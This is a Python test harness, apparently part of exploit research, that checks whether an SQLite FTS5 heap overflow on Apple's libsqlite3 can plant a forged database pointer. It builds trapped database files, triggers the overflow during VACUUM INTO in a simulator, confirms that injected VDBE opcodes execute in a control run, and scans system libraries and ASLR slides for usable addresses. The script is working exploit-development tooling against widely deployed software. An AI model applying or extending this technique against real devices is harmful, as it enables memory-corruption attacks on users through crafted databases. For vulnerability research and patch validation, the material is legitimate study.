#!/usr/bin/env python3
"""analyze.py - full replay of the issue4-ncol sub-agent (wave 33).

Subject: can the Issue 4 generalized frame encode the Mem.db pointer
A0 = 0x1e4154c08 (= pModule+0x310, dbaddr-273) when nCol grows?  The
answer established here is NO for any nCol allowed by SQLite/FTS5 on
Apple 27.3 (max 1993 in 3.53.0, compile option MAX_COLUMN=2000), and the
exact threshold (nCol >= 25679) is computed and built in the Python model.

Checks:
  1. varint_probe (actual 3.53.0 fts5 helpers): 0xE4 0x01 = 12801 (not
     228); putvarint(228) = 0x8164; putvarint(12801) = 0xE401.
  2. Apple dylib strings: MAX_COLUMN=2000, 'too many columns on %s';
     sha256 9e269802...; sqlite3.c 2-byte branch.
  3. lab max FTS5 columns (sq353, default SQLITE_MAX_COLUMN=2000):
     n=1993 accepted, n=1994 rejected 'too many columns on ft'.
  4. model: A0 tail stats (bytes 084c15e401000000, delta 12801,
     min_ncol 25679); nCol 227/228/1993 leave the frame unchanged vs 160
     (identical S, max C 133); A0 rejected at nCol 160/227/1993/12800/
     25678 and accepted only at nCol=25679; the 5 libsqlite3 zero
     candidates of dbaddr-273 all need nCol > 1993; canonical route
     byte3=0x80 impossible (0x80 0x01 non-canonical for value 1).
  5. DSC-range check: 0x275268100 (libsystem_kernel __DATA_DIRTY
     zerofill, candidate found by scan_zero.py, slide 0) encodes with
     nCol=439 (C=168 cols, select 590 o); nCol=438 rejected.  Lab run
     with PROT_READ zero page mapped at 0x275268100: READONLY VACUUM
     INTO, simulated XZone, Apple geometry: frame built, pointer
     embedded, ONE overflow, but at nCol=439 the 1024-bin free list puts
     the out buffer after the pIdxSelect aOp (next chunk fresh): no
     NBOP, VACUUM rc=0, pwn 3 rows (normal query).
     Control at nCol=168 (fake_db 0x600000000000): overflow into the
     live aOp, NBOP Integer(73) p1=2 + ResultRow(86), VACUUM rc=0,
     pwn 3 rows.  Adjacency out=aOp-1024 holds only for nCol<=168 here.
  6. optional static scans (if /tmp/nb-ios-venv + dsc libs present):
     libsqlite3.dylib -> 0 encodable zero run at nCol=1993; the 10
     extracted 27.3 dsc dylibs -> candidate 0x275268100.
Exit 0 if all checks pass.  Usage: python3 tools/analyze.py
"""
import hashlib
import os
import re
import subprocess
import sys

HERE = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
TOOLS = os.path.join(HERE, "tools")
W = os.environ.get("WORK", "/tmp/issue4-ncol")
SQ = os.environ.get("NB_SQ", "/tmp/nb-sq")
DYL = os.environ.get("NB_DYLIB", "/tmp/nb/ios/libsqlite3.dylib")
RUN = os.path.join(W, "run")
LOGS = os.path.join(HERE, "logs")
SIM = os.path.join(W, "sim_enc")
CLI = os.path.join(W, "sq353")
CLI5 = os.path.join(W, "sq355")
PROBE = os.path.join(W, "varint_probe")
sys.path.insert(0, TOOLS)
import model  # noqa: E402
import gen  # noqa: E402

os.makedirs(LOGS, exist_ok=True)
os.makedirs(RUN, exist_ok=True)
fails = 0

A0 = 0x1e4154c08
CAND = 0x275268100
ZERO_CANDIDATES = [0x1e4154c08, 0x19e948750, 0x1e0d45948, 0x1eba97f98,
                   0x1ef3ab298]


def ok(cond, msg):
    global fails
    print(("ok   " + msg) if cond else ("FAIL " + msg))
    if not cond:
        fails += 1


def filtered(text):
    return "\n".join(ln for ln in text.splitlines()
                     if not ln.startswith("[T4] cb ")) + "\n"


def check_varint_probe():
    r = subprocess.run([PROBE], text=True, capture_output=True, timeout=30)
    out = (r.stdout or "") + (r.stderr or "")
    open(os.path.join(LOGS, "varint_probe.txt"), "w").write(out)
    ok(r.returncode == 0 and "GETVARINT32 e4 01 -> n=2 v=12801" in out,
       "varint_probe 3.53.0 : getvarint32(E4 01) = 12801 (2 octets)")
    ok("GETVARINT64 e4 01 -> n=2 v=12801" in out,
       "varint_probe 3.53.0 : getvarint64(E4 01) = 12801")
    ok("PUTVARINT 228 -> n=2 hex=8164" in out,
       "varint_probe 3.53.0 : putvarint(228) = 81 64 (pas E4 01)")
    ok("PUTVARINT 12801 -> n=2 hex=e401" in out,
       "varint_probe 3.53.0 : putvarint(12801) = e4 01")
    ok("GETVARINT32 81 64 -> n=2 v=228" in out,
       "varint_probe 3.53.0 : getvarint32(81 64) = 228")


def check_static():
    c3 = open(os.path.join(SQ, "sqlite-amalgamation-3530000", "sqlite3.c"),
              encoding="utf-8", errors="replace").read()
    m = re.search(r"static int sqlite3Fts5GetVarint32.*?if \(!\(b&0x80\)\)\s*\{\s*/\* Values between 128 and 16383 \*/\s*a &= 0x7f;\s*a = a<<7;\s*\*v = a \| b;\s*return 2;", c3, re.S)
    ok(m is not None,
       "source 3.53.0 : branche 2 octets degetvarint32 = (a&0x7f)<<7 | b")
    ok(re.search(r"#define\s+OP_Integer\s+73\b", c3) is not None
       and re.search(r"#define\s+OP_ResultRow\s+86\b", c3) is not None
       and re.search(r"#define\s+OP_Halt\s+72\b", c3) is not None,
       "source 3.53.0 : opcodes Apple 73/86/72 (Integer/ResultRow/Halt)")
    if os.path.exists(DYL):
        blob = open(DYL, "rb").read()
        sha = hashlib.sha256(blob).hexdigest()
        ok(sha == "9e269802171110a4d554559400ee7df90cd1ad849618186e6a157e88b2d4123e",
           "dylib 27.3 : sha256 9e269802... (identique 27.3.1)")
        ok(b"MAX_COLUMN=2000" in blob,
           "dylib 27.3 : chaine compileoption 'MAX_COLUMN=2000'")
        ok(b"too many columns on %s" in blob,
           "dylib 27.3 : chaine 'too many columns on %s'")
        ok(b"too many columns in %s" in blob,
           "dylib 27.3 : chaine 'too many columns in %s'")
    else:
        print("skip dylib 27.3 (absent : %s)" % DYL)


def make_cols_sql(n):
    ns = ["c%d" % i for i in range(n)]
    return (".open '%s'\nCREATE VIRTUAL TABLE ft USING fts5(%s, detail=column);\n"
            "SELECT count(*) FROM pragma_table_info('ft');\n"
            % (os.path.join(RUN, "cols.db"), ", ".join(ns)))


def check_max_columns():
    db = os.path.join(RUN, "cols.db")
    for n, expect_ok, expect_txt in ((1993, True, "1993"), (1994, False, "too many columns on ft")):
        if os.path.exists(db):
            os.remove(db)
        r = subprocess.run([CLI], input=make_cols_sql(n), text=True,
                           capture_output=True, timeout=120)
        txt = (r.stdout or "") + (r.stderr or "")
        open(os.path.join(LOGS, "cols_%d.txt" % n), "w").write(txt)
        if expect_ok:
            ok(r.returncode == 0 and "\n%s\n" % expect_txt in ("\n" + txt + "\n"),
               "labo 3.53.0 : CREATE VIRTUAL TABLE fts5 a %d colonnes -> OK" % n)
        else:
            ok(r.returncode != 0 and expect_txt in txt,
               "labo 3.53.0 : CREATE VIRTUAL TABLE fts5 a %d colonnes -> rejete (%s)"
               % (n, expect_txt))


def check_model():
    ts = model.tail_stats(A0)
    ok(ts["ok"] and ts["bytes"] == "084c15e401000000"
       and ts["dmax"] == 12801 and ts["delta_need"] == 12800
       and ts["min_ncol"] == 25679,
       "modele A0 0x1e4154c08 : octets 084c15e401000000, delta max 12801, "
       "delta_need 12800, min_ncol 25679")
    ok(model.putvarint_signed(228).hex() == "8164"
       and model.putvarint_signed(12801).hex() == "e401"
       and model.parse_canonical(bytes([0x80, 0x01]))[0] is None,
       "modele : putvarint(228)=8164, putvarint(12801)=e401, 80 01 non canonique")
    # nCol 227..1993 leaves the standard frame unchanged
    base = model.design(fake_db=model.FAKE_DB, ncol=160)
    same = True
    for nc in (227, 228, 256, 1993):
        d = model.design(fake_db=model.FAKE_DB, ncol=nc)
        same = same and d["S"] == base["S"] and d["a"] == base["a"] \
            and d["v0"] == base["v0"] and max(d["C"]) == 133
    ok(same,
       "modele : nCol=160/227/228/256/1993 -> trame S identique (a=4 v0=133, max C 133)")
    # A0 rejected up to 25678, accepted only at 25679
    for nc, exp in ((160, False), (227, False), (1993, False), (12800, False),
                    (25678, False), (25679, True)):
        try:
            d = model.design(fake_db=A0, ncol=nc)
            got = True
            info = "maxC=%d C=%d input=%d" % (max(d["C"]), len(d["C"]), len(d["input"]))
        except ValueError as e:
            got = False
            info = str(e)
        ok(got == exp,
           "modele A0 nCol=%d -> %s (%s)" % (nc, "trame construite" if got else "impossible", info))
    # the 5 libsqlite3 zero candidates of dbaddr-273 need impossible nCol
    allbig = True
    details = []
    for a in ZERO_CANDIDATES:
        t = model.tail_stats(a)
        allbig = allbig and (not t["ok"] or t["min_ncol"] > 1993 or t["delta_need"] > 1993)
        details.append("%#x:%s" % (a, ("min_ncol=%d delta=%d" % (t["min_ncol"], t["dmax"])) if t["ok"] else "noncanon"))
    open(os.path.join(LOGS, "zero_candidates_stats.txt"), "w").write("\n".join(details) + "\n")
    ok(allbig and len(details) == 5,
       "modele : 5 candidats zeros libsqlite3 (dbaddr-273) tous > nCol 1993 [" + "; ".join(details) + "]")
    # positive control address: 439 columns
    tc = model.tail_stats(CAND)
    ok(tc["ok"] and tc["bytes"] == "0081267502000000"
       and tc["min_ncol"] == 439 and tc["dmax"] == 166,
       "modele 0x275268100 : octets 0081267502000000, min_ncol 439, delta 166")
    try:
        model.design(fake_db=CAND, ncol=438)
        low = True
    except ValueError:
        low = False
    ok(low is False, "modele 0x275268100 nCol=438 -> impossible")
    d = None
    try:
        d = model.design(fake_db=CAND, ncol=439)
    except ValueError as e:
        print("   design 439 error:", e)
    ok(d is not None and max(d["C"]) == 438 and len(d["C"]) == 168
       and len(d["input"]) == 809,
       "modele 0x275268100 nCol=439 -> trame construite (a=%s v0=%s maxC=438, "
       "C=168 colonnes, poslist 809 o)" % (d["a"] if d else "-", d["v0"] if d else "-"))
    # slide note (informational)
    good = 0
    tot = 0
    for k in range(0, (0x30000000 // 0x4000) // 4096 + 1):
        slide = k * 4096 * 0x4000
        if slide >= 0x30000000:
            break
        t = model.tail_stats(CAND + slide)
        if t["ok"] and t["dmax"] <= 1994 and t["min_ncol"] <= 1993:
            good += 1
        tot += 1
    print("note : candidat 0x275268100 + slide (echantillon %d slides 16K-alignes "
          "sur 0..0x30000000) : %d encodable(s) -> a re-verifier par slide" % (tot, good))


def pwn_rows(outdb, cli=None):
    cli = cli or CLI
    script = ".dbconfig defensive off\n.dbconfig writable_schema on\nSELECT count(*) FROM pwn;\n"
    r = subprocess.run([cli, outdb], input=script, text=True,
                       capture_output=True, timeout=30)
    lines = [ln for ln in (r.stdout or "").splitlines() if re.fullmatch(r"\d+", ln)]
    return int(lines[-1]) if lines else -1


def check_lab_pos():
    db = os.path.join(RUN, "pos.db")
    resc = gen.build(db, CLI, db_addr=CAND, ncol=439, twice=True, verbose=False)
    d = resc["design"]
    open(os.path.join(LOGS, "gen_pos.txt"), "w").write(
        "db=%#x ncol=439 S=%d input=%d C=%d maxC=%d a=%d v0=%d select_len=%d\n"
        % (CAND, len(d["S"]), len(d["input"]), len(d["C"]), max(d["C"]), d["a"],
           d["v0"], resc["select_len"]))
    ok(os.path.exists(db + "_vac.db") and resc["select_len"] == 590,
       "labo pos : base + base piegee _vac.db (nCol=439, 168 colonnes, select 590 o)")
    # verify T frame embeds 0x275268100 in both Mem.db fields
    T = d["T"]
    m0db = int.from_bytes(T[896 + 24:896 + 32], "little")
    m1db = int.from_bytes(T[960 + 24:960 + 32], "little")
    ok(m0db == CAND and m1db == CAND,
       "labo pos : aVar[0].db = aVar[1].db = 0x275268100 dans la trame S")
    env = dict(os.environ, NB_DBG="1", NB_REPORT="1", NB_FAKE_ADDR=hex(CAND))
    outdb = os.path.join(RUN, "out_pos.db")
    r = subprocess.run([SIM, "run", db + "_vac.db", outdb], text=True,
                       capture_output=True, env=env, timeout=120)
    out = filtered((r.stdout or "") + (r.stderr or ""))
    open(os.path.join(LOGS, "pos_sim.txt"), "w").write(out)
    ok("NBI4 fake_db=0x275268100" in out,
       "labo pos : page zero PROT_READ mappee a 0x275268100 (mmap-ro)")
    m = re.search(r"NBREADY .*aVar_off=0x380 apCsr_off=0x368 nOp=18 nOpAlloc=25 "
                  r"nMem=7 nVar=2 nCursor=3 sizeofMem=64 sizeofOp=40", out)
    ok(m is not None,
       "labo pos : pIdxSelect NBREADY : aVar=aOp+0x380, apCsr=aOp+0x368, "
       "nOp=18 nOpAlloc=25 nMem=7 nVar=2 nCursor=3, Mem=64, Op=40")
    ok(out.count("XZOVERFLOW rowid=1") == 1,
       "labo pos : un seul XZOVERFLOW (2e MATCH sans colset ne deborde pas)")
    m = re.search(r"XZOVERFLOW rowid=1 out\.p=(0x[0-9a-f]+) out\.n=1024 nSpace=1024 block=1024 "
                  r".*?len=1024 write_end=2048 beyond_block=1024 src_head=([0-9a-f]+)"
                  r".*?XZREPORT tag=overflow ptr=\1 .*?block_end=(0x[0-9a-f]+)"
                  r".*?XZREPORT (next[^\n]*)", out, re.S)
    dhex = d["S"][1024:1056].hex()
    ok(m is not None, "labo pos : XZOVERFLOW 1024 o et rapport voisin presents")
    if m:
        outp = int(m.group(1), 16)
        block_end = int(m.group(3), 16)
        ok(block_end == outp + 1024,
           "labo pos : block_end == out.p+1024")
        ok(m.group(2) == dhex,
           "labo pos : src_head == debut de S (S[1024:1056], slot 0 forge)")
        ok(m.group(4).startswith("next=") and "state=fresh" in m.group(4),
           "labo pos : nCol=439 -> voisin = bloc neuf (pas l'aOp vivant) : "
           "le debordement rate l'aOp")
    nb = re.search(r"NBREADY .*aOp=(0x[0-9a-f]+) aVar=0x[0-9a-f]+ aMem=.*?aVar_off=0x380 "
                   r"apCsr_off=0x368 nOp=18 nOpAlloc=25 nMem=7 nVar=2 nCursor=3 "
                   r"sizeofMem=64 sizeofOp=40", out)
    ok(nb is not None and "NBOP n=" not in out,
       "labo pos : aucun NBOP (aOp intact : programme forge non execute)")
    ok("NBEXP " not in out,
       "labo pos : NBEXP=0 (aucun reprepare : expmask=0 sur Apple/3.53)")
    pre = re.findall(r"NBSEEK pre .*?expmask=([0-9a-f]+) expired=(\d+)", out)
    ok(len(pre) == 2 and all(x == ("0", "0") for x in pre),
       "labo pos : 2 NBSEEK pre avec expmask=0 expired=0")
    posts = re.findall(r"NBSEEK post p=0x[0-9a-f]+ vdbe=0x[0-9a-f]+ rc=(-?\d+) val=(-?\d+) "
                       r"iPg=(-?\d+) bDlidx=(\d+)", out)
    posts = [tuple(int(x) for x in p) for p in posts]
    ok(len(posts) == 2 and posts[0] == (100, 2, 1, 0) and posts[1] == (100, 2, 1, 0),
       "labo pos : 2 NBSEEK post rc=100 val=2 iPg=1 bDlidx=0")
    ok(r.returncode == 0 and "SIMSEGV" not in out and "NBSAVEPOINT" not in out,
       "labo pos : sim_enc rc=0, aucun SIGSEGV, aucun NBSAVEPOINT")
    ok("VACUUM main INTO " in out and ": rc=0 extended=0" in out,
       "labo pos : VACUUM main INTO rc=0")
    cl = re.search(r"NBCLEAR p=0x[0-9a-f]+ aOp=0x[0-9a-f]+ aVar=0x[0-9a-f]+ "
                   r"aVar0db=(0x[0-9a-f]+) .*?nOp=18 nOpAlloc=25 nVar=2 nMem=7", out)
    ok(cl is not None and int(cl.group(1), 16) != CAND,
       "labo pos : finalisation pIdxSelect avec aVar[0].db normal (pas 0x275268100), "
       "pas de crash")
    rows = pwn_rows(outdb)
    ok(rows == 3, "labo pos : table pwn de la base compactee = %d ligne(s) (attendu 3)" % rows)
    return out


def check_lab_ctrl168():
    """Positive control at nCol=168 with a trivially encodable fake_db."""
    db = os.path.join(RUN, "ctrl168.db")
    resc = gen.build(db, CLI, db_addr=0x600000000000, ncol=168, twice=True, verbose=False)
    d = resc["design"]
    open(os.path.join(LOGS, "gen_ctrl168.txt"), "w").write(
        "db=%#x ncol=168 S=%d input=%d C=%d maxC=%d a=%d v0=%d select_len=%d\n"
        % (0x600000000000, len(d["S"]), len(d["input"]), len(d["C"]), max(d["C"]),
           d["a"], d["v0"], resc["select_len"]))
    env = dict(os.environ, NB_DBG="1", NB_REPORT="1")
    outdb = os.path.join(RUN, "ctrl168_out.db")
    if os.path.exists(outdb):
        os.remove(outdb)
    r = subprocess.run([SIM, "run", db + "_vac.db", outdb], text=True,
                       capture_output=True, env=env, timeout=120)
    out = filtered((r.stdout or "") + (r.stderr or ""))
    open(os.path.join(LOGS, "ctrl168_sim.txt"), "w").write(out)
    ok(r.returncode == 0 and out.count("XZOVERFLOW rowid=1") == 1,
       "controle nCol=168 : sim_enc rc=0, un XZOVERFLOW")
    m = re.search(r"XZOVERFLOW rowid=1 out\.p=(0x[0-9a-f]+) .*?XZREPORT tag=overflow ptr=\1 "
                  r".*?block_end=(0x[0-9a-f]+).*?XZREPORT next seq=\d+ alive=1 ptr=(0x[0-9a-f]+) "
                  r"req=1000 block=1024 .*?head=([0-9a-f]+)", out, re.S)
    dhex = d["S"][1024:1056].hex()
    ok(m is not None and int(m.group(3), 16) == int(m.group(2), 16)
       and m.group(4) == dhex,
       "controle nCol=168 : voisin vivant = out.p+1024 (aOp du pIdxSelect), "
       "tete = S[1024:1056]")
    nbo = re.findall(r"NBOP n=\d+ aOp=(0x[0-9a-f]+) slot=(\d+) op=(\d+) p4t=(-?\d+) "
                     r"p5=(\d+) p1=(-?\d+) p2=(-?\d+) p3=(-?\d+)", out)
    ok(len(nbo) >= 2 and nbo[0][1] == "0" and nbo[0][2] == "73"
       and int(nbo[0][5]) == 2 and int(nbo[0][6]) == 1 and nbo[0][3] == "0",
       "controle nCol=168 : NBOP slot 0 = OP_Integer(73) p1=2 p2=1 p4type=0")
    ok(len(nbo) >= 2 and nbo[1][1] == "1" and nbo[1][2] == "86"
       and int(nbo[1][5]) == 1 and int(nbo[1][6]) == 1 and nbo[1][3] == "0",
       "controle nCol=168 : NBOP slot 1 = OP_ResultRow(86) p1=1 p2=1 p4type=0")
    ok("NBEXP " not in out and "SIMSEGV" not in out,
       "controle nCol=168 : NBEXP=0, aucun SIGSEGV")
    ok("VACUUM main INTO " in out and ": rc=0 extended=0" in out,
       "controle nCol=168 : VACUUM main INTO rc=0")
    ok(re.search(r"NBCLEAR .*aVar0db=0x600000000000.*nOp=18 nOpAlloc=25 nVar=2 nMem=7", out) is not None,
       "controle nCol=168 : finalisation pIdxSelect aVar[0].db=0x600000000000, pas de crash")
    rows = pwn_rows(outdb)
    ok(rows == 3, "controle nCol=168 : pwn = %d ligne(s) (attendu 3)" % rows)
    return out


def check_control355():
    vac = os.path.join(RUN, "pos.db_vac.db")
    outdb = os.path.join(RUN, "out355.db")
    if os.path.exists(outdb):
        os.remove(outdb)
    r = subprocess.run([CLI5, vac, "VACUUM main INTO '%s';" % outdb],
                       text=True, capture_output=True, timeout=60)
    txt = (r.stdout or "") + (r.stderr or "")
    ok("corruption in table" in txt and r.returncode != 0,
       "controle 3.55.0 : VACUUM rejete (%s, rc=%d)"
       % (txt.strip().splitlines()[-1] if txt.strip() else "(vide)", r.returncode))


def check_scans():
    try:
        import lief  # noqa: F401
        has_lief = True
    except Exception:
        has_lief = False
    if not has_lief:
        print("skip scans statiques (lief absent de ce python)")
        return
    scanner = os.path.join(TOOLS, "scan_zero.py")
    if os.path.exists(DYL):
        r = subprocess.run([sys.executable, scanner, DYL, "--ncol", "1993"],
                           text=True, capture_output=True, timeout=240)
        out = (r.stdout or "") + (r.stderr or "")
        open(os.path.join(LOGS, "scan_libsqlite3.txt"), "w").write(out)
        ok(r.returncode == 0 and "libsqlite3.dylib" in out and "TOTAL hits=0" in out,
           "scan libsqlite3.dylib (nCol<=1993) : aucune plage zero encodable")
    else:
        print("skip scan libsqlite3 (absent)")
    dscdir = os.path.join(W, "dsc")
    libs = sorted(os.path.join(dscdir, f) for f in os.listdir(dscdir)) \
        if os.path.isdir(dscdir) else []
    libs = [p for p in libs if p.endswith(".dylib")]
    if libs:
        r = subprocess.run([sys.executable, scanner] + libs + ["--ncol", "1993"],
                           text=True, capture_output=True, timeout=240)
        out = (r.stdout or "") + (r.stderr or "")
        open(os.path.join(LOGS, "scan_dsc.txt"), "w").write(out)
        ok(r.returncode == 0 and "cand 0x275268100" in out,
           "scan %d dylibs dsc 27.3 (slide 0, nCol<=1993) : candidat 0x275268100 "
           "(libsystem_kernel __common zerofill)" % len(libs))
    else:
        print("skip scan dsc (%s absent)" % dscdir)


def main():
    check_varint_probe()
    check_static()
    check_max_columns()
    check_model()
    check_lab_pos()
    check_lab_ctrl168()
    check_control355()
    check_scans()
    print()
    if fails:
        print("== %d FAIL" % fails)
        return 1
    print("== ALL OK")
    return 0


if __name__ == "__main__":
    sys.exit(main())
